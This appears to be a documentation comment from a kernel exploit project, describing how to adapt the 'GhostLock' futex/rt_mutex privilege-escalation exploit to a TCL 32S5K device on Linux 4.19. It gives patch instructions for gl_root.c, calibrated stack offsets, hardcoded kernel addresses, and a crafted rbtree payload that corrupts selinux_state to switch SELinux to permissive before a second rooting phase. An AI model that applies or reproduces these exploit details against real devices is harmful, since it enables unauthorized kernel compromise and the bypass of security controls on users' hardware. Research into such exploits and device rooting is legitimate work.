/*
 * GhostLock code patches for TCL 32S5K (kernel 4.19.116+)
 *
 * Two changes needed vs upstream GhostLock for kara (4.14):
 *
 * ═══════════════════════════════════════════════════════════════════
 * PATCH 1: pfn_offset as direct value (not kernel address)
 * ═══════════════════════════════════════════════════════════════════
 *
 * Problem: Our kernel has CONFIG_ARM_PATCH_PHYS_VIRT=n, so there is no
 *          __pv_phys_pfn_offset variable. PHYS_PFN_OFFSET is a compile-time
 *          constant (0x20000). The profile stores this directly.
 *
 * Fix in gl_root.c, function validate_loaded_profile():
 *   Remove g_profile.pfn_offset from the addresses[] array (line ~1037).
 *
 *   In the addresses[] initializer, change:
 *       g_profile.selinux_status_page, g_profile.mem_map,
 *       g_profile.pfn_offset,
 *   To:
 *       g_profile.selinux_status_page, g_profile.mem_map,
 *
 * Fix in gl_root.c, function gl_status_page_va():
 *   Replace:
 *       !kernel_read_u32(fd, g_profile.pfn_offset, &pfnoff))
 *   With:
 *       !(kernel_ptr(g_profile.pfn_offset)
 *         ? kernel_read_u32(fd, g_profile.pfn_offset, &pfnoff)
 *         : (pfnoff = g_profile.pfn_offset, 1)))
 *
 *   This reads pfnoff from kernel memory if pfn_offset looks like
 *   a kernel pointer, otherwise uses it as the direct PFN value.
 *
 * ═══════════════════════════════════════════════════════════════════
 * PATCH 2: selinux_enforcing — 4.19 struct selinux_state layout
 * ═══════════════════════════════════════════════════════════════════
 *
 * Info only, no code change needed.
 *
 * In 4.14 (kara), selinux_enforcing was a standalone int variable.
 * In 4.19, it's a bool at byte offset +1 in struct selinux_state.
 *
 * The profile sets selinux_enforcing = 0xc1339670 (selinux_state base).
 * kernel_set_permissive() writes 2 zero bytes at addr+1, which zeroes
 * the enforcing bool at selinux_state+1. This works correctly.
 *
 * The final check `return after == 0` will evaluate to false (because
 * selinux_state.initialized at byte +3 is non-zero), but the return
 * value is ignored by the caller (line 1519).
 *
 * ═══════════════════════════════════════════════════════════════════
 * VALUES THAT NEED RUNTIME CALIBRATION
 * ═══════════════════════════════════════════════════════════════════
 *
 * stamp_waiter_depth (0x168) and stamp_copy_depth (0x218):
 *   CALCULATED from vmlinux.elf disassembly (not kara values).
 *   BUG FIX: original calc omitted tcp_setsockopt frame (0x48).
 *
 *   Waiter path (depth from stack top):
 *     pt_regs(0x48) + sys_futex(push9+sub0x24=0x48) +
 *     do_futex(push9+sub0xfc=0x120, waiter at sp+0x48)
 *     → depth = 0x48 + 0x48 + (0x120 - 0x48) = 0x168
 *
 *   Copy path (depth from stack top):
 *     pt_regs(0x48) + sys_setsockopt(push9+sub0x14=0x38) +
 *     sock_common_setsockopt(push6+sub8=0x20) +
 *     tcp_setsockopt(push9+sub0x24=0x48) +
 *     ipv6_setsockopt(push9+sub0x16c=0x190, greqs at sp+0x60)
 *     → depth = 0x48 + 0x38 + 0x20 + 0x48 + (0x190 - 0x60) = 0x218
 *
 *   delta = 0x168 - 0x218 = -0xB0 → full waiter coverage
 *   (payload at buf[176..211] of 260-byte copy buffer)
 *
 *   Key evidence:
 *     - rt_mutex_waiter at do_futex sp+0x48: confirmed from
 *       0xc01d1730 (add sb, sp, 0x48; bl rt_mutex_init_waiter)
 *     - group_source_req at ipv6_setsockopt sp+0x60: confirmed from
 *       0xc0aedfa4 (add r5, sp, 0x60) before arm_copy_from_user
 *       with size 0x104 (=260, sizeof(struct group_source_req))
 *     - futex_wait_requeue_pi is INLINED into do_futex (2668-byte
 *       function, no bl to sub-functions except mcount/stack_chk)
 *
 *   May still need ±tuning at runtime if actual stack alignment or
 *   compiler padding differs from what the disassembly shows.
 *
 * futex_hash_buckets (0x400 = 1024):
 *   Computed as roundup_pow_of_two(256 * nr_cpus) = 256*4 = 1024.
 *   Should be correct for 4-CPU system but can be verified at runtime
 *   by reading the value at 0xc12212d8 with kernel_read_u32.
 *
 * ═══════════════════════════════════════════════════════════════════
 * --selinux-only: phase 1 SELinux permissive via tree_entry write
 * ═══════════════════════════════════════════════════════════════════
 *
 * Problem: shell domain cannot open /dev/ashmem (SELinux EACCES).
 * Solution: two-phase exploit. Phase 1 uses --selinux-only to zero
 * selinux_state.enforcing via the rbtree write, then phase 2 runs
 * the normal exploit with ashmem accessible.
 *
 * Key insight: in rt_mutex_adjust_prio_chain, pi_tree_entry
 * dequeue/enqueue only happens when the TOP WAITER changes.
 * With a single waiter, the top waiter is always the same, so
 * pi_tree_entry operations are SKIPPED.  The write primitive
 * goes through TREE_ENTRY (lock waiters), not pi_tree_entry.
 *
 * CONSTRAINT: CONFIG_CPU_SW_DOMAIN_PAN=y — the kernel cannot
 * access user-space addresses from kernel mode.  After rb_erase,
 * the re-insertion traverses the rbtree.  If the root points to
 * selinux_state, its children contain policycap values (e.g.
 * 0x00010101), which are user-space addresses → domain fault.
 *
 * FIX: use selinux_safe_parent (a writable .bss address inside
 * __log_buf with byte1=0x00) as the parent pointer.  This keeps
 * the root pointing to our controlled reclaim page, so the
 * re-insertion traverses only kernel memory.
 *
 * tree_entry payload for --selinux-only:
 *   rb_parent_color = safe_parent | 1  (value written to selinux_state)
 *   rb_right        = 0
 *   rb_left         = selinux_state (0xc1339670)
 *
 * rb_erase Case 2 (left child, no right child) at c0b6a6f4:
 *   __rb_change_child: writes selinux_state to safe_parent+4 or +8
 *     → corrupts a few bytes in __log_buf (harmless)
 *   tmp->rb_parent_color = pc → *(selinux_state) = safe_parent|1
 *     → byte1 (enforcing) = 0x00 → SELinux permissive
 *     → bit0=1 → BLACK → rb_insert_color breaks immediately
 *
 * Root stays at page_base+0x140 (reclaim page waiter, prio=0).
 * Re-insertion: new waiter prio (0x7fffffff) > 0 → go RIGHT
 * → rb_right at page_base+0x144 = NULL → insert here.
 * Parent color bit0=1 (BLACK) → no rebalancing. Safe exit.
 *
 * selinux_state struct layout (from binary analysis):
 *   +0: disabled (or unknown bool)
 *   +1: enforcing (confirmed: avc_denied ldrb [r5,#1])
 *   +2: checkreqprot
 *   +3: initialized
 *   +4..9: policycap[0..5] = {1,1,1,0,0,1}
 *
 * selinux_safe_parent = 0xC1300000 (inside __log_buf):
 *   __log_buf at 0xC12FCCA8, size 0x20000 (CONFIG_LOG_BUF_SHIFT=17)
 *   0xC1300000 is offset 0x3358 into the log buffer.
 */
#endif /* intentionally no matching #ifndef — this is documentation only */
